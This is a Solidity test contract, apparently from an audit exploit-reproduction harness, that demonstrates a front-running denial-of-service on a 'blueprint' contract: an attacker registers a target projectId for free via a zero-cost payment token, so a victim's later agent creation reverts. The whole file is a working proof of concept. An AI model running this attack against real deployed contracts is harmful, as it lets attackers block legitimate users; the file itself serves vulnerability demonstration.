// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_295_L06_r2 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER1 = address(0xA11CE1);
    address constant ATTACKER2 = address(0xA11CE2);
    bytes32 constant PID_BEFORE = keccak256("pid_before");
    bytes32 constant PID_TARGET = keccak256("pid_target");
    MockERC20 freeToken;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        freeToken = new MockERC20();
        blueprint.addPaymentAddress(address(freeToken));
        blueprint.setCreateAgentTokenCost(address(freeToken), 0);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);
        _victim(VICTIM);
        _attacker(ATTACKER1);
        _attacker(ATTACKER2);
        _measureToken(address(mockToken));

        _setup();

        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            PID_BEFORE, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(VICTIM);
        bool okBefore = _probe("agentCreate", address(blueprint), dataBefore);

        // Attacker 1 claims the projectId cheaply (zero-cost token config).
        vm.prank(ATTACKER1);
        blueprint.createAgentWithToken(PID_TARGET, "proposal", address(0), "server", address(freeToken));

        // Attacker 2 racing the same projectId reverts (projectId already exists).
        vm.prank(ATTACKER2);
        vm.expectRevert("projectId already exists");
        blueprint.createAgentWithToken(PID_TARGET, "proposal", address(0), "server", address(mockToken));

        // Victim's fresh legitimate agent creation for the same projectId now reverts.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            PID_TARGET, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(VICTIM);
        bool okAfter = _probe("agentCreate", address(blueprint), dataAfter);

        assertTrue(okBefore, "before probe failed");
        assertFalse(okAfter, "after probe succeeded - no DoS");
    }
}

